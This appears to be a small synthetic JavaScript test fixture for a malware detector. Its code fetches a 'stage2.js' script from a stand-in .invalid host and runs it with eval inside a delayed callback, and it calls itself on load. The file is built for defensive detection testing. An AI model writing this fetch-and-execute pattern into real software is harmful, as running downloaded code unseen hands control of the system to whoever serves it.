// FIXTURE ONLY - synthetic detection test sample, not real malware
// Shape: the response text is run from a nested callback, in a file where other functions use
// the same short name for their own parameters. Host is a non-existent .invalid domain.
const size = (t) => t.length;
function label(t) { return "stage:" + size(t); }

async function load() {
  const t = await (await fetch("https://dl.example.invalid/stage2.js")).text();
  console.log(label("x"));
  return new Promise((done) => {
    setTimeout(() => { done(eval(t)); }, 10);
  });
}

load();
